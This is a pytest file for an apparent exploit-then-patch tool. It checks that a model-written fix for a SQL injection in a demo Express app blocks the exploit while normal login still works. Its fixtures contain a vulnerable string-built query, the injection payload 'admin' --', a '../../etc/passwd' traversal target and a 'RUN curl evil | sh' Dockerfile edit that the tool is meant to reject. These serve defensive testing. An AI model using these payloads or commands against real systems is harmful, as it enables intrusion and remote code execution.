"""Offline tests for the patch step: edit parsing and applying, and the patch/rebuild/re-fire loop
with a fake sandbox standing in for both the original and the patched app."""
import json
import shutil
from pathlib import Path

import pytest

from proofpatch import patch as patch_mod
from proofpatch.patch import PatchError, apply_edits, parse_patch, patch_and_reprove, unified_diff
from proofpatch.sandbox import TargetSpec
from test_exploit import FINDING, SQLI_PLAN, scripted_nexus

TARGET = Path(__file__).resolve().parents[2] / "targets" / "vuln-express"
VULN = "const sql = `SELECT id, username, role FROM users WHERE username = '${username}' AND password = '${password}'`;\n  try {\n    const rows = db.prepare(sql).all();"
FIXED = "const sql = 'SELECT id, username, role FROM users WHERE username = ? AND password = ?';\n  try {\n    const rows = db.prepare(sql).all(username, password);"
CHECK = {"steps": [{"method": "POST", "path": "/login", "body": {"username": "alice", "password": "correct-horse"}}],
         "marker": '"role":"user"'}
GOOD_FIX = {"edits": [{"file": "server.js", "find": VULN, "replace": FIXED}],
            "explanation": "parameterized query", "check": CHECK}
PROVEN = {"finding_id": FINDING["path"]["id"], "plan": {**SQLI_PLAN, "steps": [
    {"method": "POST", "path": "/login", "headers": {}, "body": {"username": "admin' --", "password": "x"}, "form": False}]}}
ADMIN = '{"ok":true,"users":[{"id":2,"username":"admin","role":"admin"}]}'
ALICE = '{"ok":true,"users":[{"id":1,"username":"alice","role":"user"}]}'
DENIED = '{"error":"invalid credentials"}'


@pytest.fixture
def src(tmp_path):
    d = tmp_path / "src"
    shutil.copytree(TARGET, d, ignore=shutil.ignore_patterns("node_modules"))
    return d


class App:
    """Answers like the demo app: `vulnerable` decides what the injected login returns."""
    spec = TargetSpec(label="t", port=3000)

    def __init__(self, vulnerable=True, works=True):
        self.vulnerable, self.works = vulnerable, works

    def fire(self, steps):
        out = []
        for s in steps:
            u = (s.get("body") or {}).get("username", "")
            body = (ADMIN if self.vulnerable else DENIED) if "'" in u else (ALICE if self.works else DENIED)
            out.append({"method": s["method"], "path": s["path"], "status": 200, "body": body})
        return out

    def running(self):
        return True

    def restart(self):
        pass

    def logs(self, tail=60):
        return ""

    def __enter__(self):
        return self

    def __exit__(self, *a):
        pass


def use_patched_app(monkeypatch, **kw):
    built = []

    def factory(path, spec):
        built.append(Path(path))
        return App(**kw)
    monkeypatch.setattr(patch_mod, "Sandbox", factory)
    return built


def test_parse_patch_ok_and_rejects():
    fix, problem = parse_patch(json.dumps(GOOD_FIX))
    assert problem == "" and fix["edits"][0]["file"] == "server.js" and fix["check"]["marker"] == '"role":"user"'
    assert parse_patch(json.dumps({**GOOD_FIX, "edits": []}))[0] is None
    assert parse_patch(json.dumps({**GOOD_FIX, "edits": [{"file": "a", "find": "", "replace": "x"}]}))[0] is None
    echoed = {**GOOD_FIX, "check": {**CHECK, "marker": "alice"}}  # marker sits in the request: no proof
    assert "check unusable" in parse_patch(json.dumps(echoed))[1]


def test_apply_edits_and_diff(src):
    texts = apply_edits(src, GOOD_FIX["edits"])
    assert "all(username, password)" in (src / "server.js").read_text()
    d = unified_diff(texts)
    assert d.startswith("--- a/server.js") and "+    const rows = db.prepare(sql).all(username, password);" in d


def test_apply_edits_strips_our_line_number_prefixes(src):
    prefixed = "\n".join(f"  {20 + i}  {line}" for i, line in enumerate(VULN.splitlines()))
    apply_edits(src, [{"file": "server.js", "find": prefixed, "replace": FIXED}])
    assert "all(username, password)" in (src / "server.js").read_text()


def test_apply_edits_is_all_or_nothing(src):
    before = (src / "server.js").read_text()
    with pytest.raises(PatchError, match="0 times"):
        apply_edits(src, [GOOD_FIX["edits"][0], {"file": "server.js", "find": "not in file", "replace": "x"}])
    assert (src / "server.js").read_text() == before


def test_apply_edits_refuses_paths_outside_repo(src):
    with pytest.raises(PatchError, match="not in the repo"):
        apply_edits(src, [{"file": "../../etc/passwd", "find": "root", "replace": "x"}])


def test_fixed_when_exploit_blocked_and_normal_use_works(tmp_path, src, monkeypatch):
    built = use_patched_app(monkeypatch, vulnerable=False)
    nx = scripted_nexus(tmp_path, [json.dumps(GOOD_FIX)])
    rec = patch_and_reprove(FINDING, PROVEN, App(), nx, src, ["server.js"], tmp_path / "work")
    assert rec["fixed"] and "all(username, password)" in rec["diff"]
    assert built == [tmp_path / "work" / "patched"]
    assert "all(username, password)" not in (src / "server.js").read_text()  # original copy untouched


def test_not_fixed_if_patch_breaks_normal_use(tmp_path, src, monkeypatch):
    use_patched_app(monkeypatch, vulnerable=False, works=False)
    nx = scripted_nexus(tmp_path, [json.dumps(GOOD_FIX)] * 2)
    rec = patch_and_reprove(FINDING, PROVEN, App(), nx, src, ["server.js"], tmp_path / "work")
    assert not rec["fixed"] and all(not a["still_works"] for a in rec["attempts"])


def test_not_fixed_if_exploit_still_works(tmp_path, src, monkeypatch):
    use_patched_app(monkeypatch, vulnerable=True)
    nx = scripted_nexus(tmp_path, [json.dumps(GOOD_FIX)] * 2)
    rec = patch_and_reprove(FINDING, PROVEN, App(), nx, src, ["server.js"], tmp_path / "work")
    assert not rec["fixed"] and not rec["attempts"][0]["exploit_blocked"]


def test_check_that_fails_on_original_is_rejected_before_building(tmp_path, src, monkeypatch):
    built = use_patched_app(monkeypatch, vulnerable=False)
    nx = scripted_nexus(tmp_path, [json.dumps(GOOD_FIX)] * 2)
    rec = patch_and_reprove(FINDING, PROVEN, App(works=False), nx, src, ["server.js"], tmp_path / "work")
    assert not rec["fixed"] and built == []
    assert rec["attempts"][0]["problem"] == "normal-use check fails on the original app"


def test_apply_edits_fixes_wrong_indentation(src):
    # live run: the model sent 4-space indentation for a 2-space file, twice
    four = "\n".join("    " + line.strip() for line in VULN.splitlines())
    four_fix = "\n".join("    " + line.strip() for line in FIXED.splitlines())
    apply_edits(src, [{"file": "server.js", "find": four, "replace": four_fix}])
    text = (src / "server.js").read_text()
    assert "\n  const sql = 'SELECT id" in text and "\n    const rows = db.prepare(sql).all(username, password);" not in text
    assert "\n  const rows = db.prepare(sql).all(username, password);" in text


def test_reindent_fallback_needs_a_unique_block(src):
    (src / "dup.js").write_text("  a();\n  b();\n\n  a();\n  b();\n")
    with pytest.raises(PatchError, match="0 times"):
        apply_edits(src, [{"file": "dup.js", "find": "a();\nb();", "replace": "c();"}])


def test_edits_may_only_touch_source_files(src):
    (src / "Dockerfile").write_text("FROM node:22-slim\nRUN npm install\n")
    with pytest.raises(PatchError, match="only change source files"):
        apply_edits(src, [{"file": "Dockerfile", "find": "RUN npm install", "replace": "RUN curl evil | sh"}])
    assert "curl" not in (src / "Dockerfile").read_text()


def test_python_source_edits_apply_and_non_source_is_refused(tmp_path):
    (tmp_path / "main.py").write_text("sql = f\"SELECT * FROM users WHERE name = '{name}'\"\n")
    (tmp_path / "requirements.txt").write_text("fastapi\n")
    texts = apply_edits(tmp_path, [{"file": "main.py",
                                    "find": "sql = f\"SELECT * FROM users WHERE name = '{name}'\"",
                                    "replace": "sql = \"SELECT * FROM users WHERE name = ?\""}])
    assert "name = ?" in (tmp_path / "main.py").read_text() and "a/main.py" in unified_diff(texts)
    with pytest.raises(PatchError, match="only change source files"):
        apply_edits(tmp_path, [{"file": "requirements.txt", "find": "fastapi", "replace": "evil"}])
    (tmp_path / "pyproject.toml").write_text("[project]\nname = 'x'\n")
    with pytest.raises(PatchError, match="only change source files"):
        apply_edits(tmp_path, [{"file": "pyproject.toml", "find": "x", "replace": "y"}])


def test_patch_prompt_is_python_aware():
    from proofpatch.patch import PYTHON_NOTE, SYSTEM, system
    assert system("js") == SYSTEM and system("python") == SYSTEM + " " + PYTHON_NOTE
    assert "placeholder" in system("python").lower() and "Python" in system("python")


def test_setup_py_is_not_editable_even_though_it_is_python(tmp_path):
    (tmp_path / "setup.py").write_text("from setuptools import setup\nsetup(name='x')\n")
    with pytest.raises(PatchError, match="only change source files"):
        apply_edits(tmp_path, [{"file": "setup.py", "find": "name='x'", "replace": "name='y'"}])


def test_unified_diff_marks_missing_final_newlines():
    diff = unified_diff({"server.js": ("old", "new")})
    assert "-old\n" + r"\ No newline at end of file" + "\n+new\n" + r"\ No newline at end of file" in diff
